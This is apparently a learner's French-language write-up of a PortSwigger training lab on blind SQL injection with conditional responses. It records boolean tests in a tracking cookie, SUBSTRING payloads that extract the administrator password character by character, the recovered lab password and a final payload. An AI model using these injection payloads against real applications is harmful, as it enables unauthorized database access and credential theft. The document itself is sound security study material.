---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: practitioner
difficulte: practitioner
statut: termine
aide: seul
date: 2026-11-30
tags:
  - type/writeup
  - portswigger
---
# Blind SQL injection with conditional responses

> [!question] Objectif du lab
> <!-- colle l'énoncé du lab -->
> This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
> 
> The results of the SQL query are not returned, and no error messages are displayed. But the application includes a `Welcome back` message in the page if the query returns any rows.
> 
> The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user.
> 
> To solve the lab, log in as the `administrator` user.

## 1. Analyse
- **Fonctionnalité ciblée** :  Tracking cookie qui nous indique si oui ou non 
- **Point d'entrée / paramètre** : Le cookie
- **Hypothèse** : On connais déjà le nom d'utilisateur de l'admin on a juste à retrouver le mots de passe, on va utiliser la requête suivante :
  ```SQL
  
   AND SUBSTRING((SELECT Password FROM Users WHERE username='Administrator'), 1, 1) > 'c
  ```

## 2. Démarche
<!-- requêtes Burp clés, ce que tu as testé, ce qui n'a PAS marché et pourquoi -->
Dabord on va tester avec '1'='1 
![[Pasted image 20261130220254.png]]
On obtient bien le "Welcome Back" on va tester avec 1=2 pour ne pas l'avoir ! 
Effectivement avec 1 = 2 on ne l'obtient pas 

on va donc lancer l'injection de condition 
```SQL
AND SUBSTRING((SELECT Password FROM Users WHERE username='Administrator'), 1, 1) > 'a
```
Pas concluant ! 
Je m'étais trompé dans la consigne le nom des tables est en minuscule : 

```SQL 
AND SUBSTR((SELECT password FROM users WHERE username='administrator'), 1, 1) > ' a
```

Okay autre erreur, il ne faut pas d'espace entre le ' finale et la lettre sinon ça ne marche pas (logique car le guillement de la requête originale ferme la quote) 

Une requête valide : 
```SQL
AND SUBSTRING((SELECT password FROM users WHERE username='administrator'), 1, 1) > 'a
```

Okay première lettre c'est le `x` avec la requête 
```SQL 
AND SUBSTRING((SELECT password FROM users WHERE username='administrator'), 1, 1) = 'x
```
Qui donne True

chaine finale = `xdz3p4jifl5mnz0xub7f`
## 3. Payload / exploit final
```
rLYkL4dQgkmgipJK' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'), 21, 1) > 'A
```

## 4. Pourquoi ça marche
<!-- l'explication côté serveur, avec tes mots -->

ça marche car le cookie et ce qu'on rentre dedans est directement concaténer à la requête SQL sans vérification. C'est juste long 
## 5. Ce que j'ai appris
- Ne pas oublier les chiffres mais faire attention les lettre sont aussi des chiffres vaut mieux commencer par les lettres
- Commencer par a et pas par 0 car a est toujours plus grand que 0 si c'est pas supérieur a `a` go faire le 0.
- Lorsqu'on a toute la chaine le serveur renvoie pas une erreur il n'affiche juste plus jamais le mdp 
- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

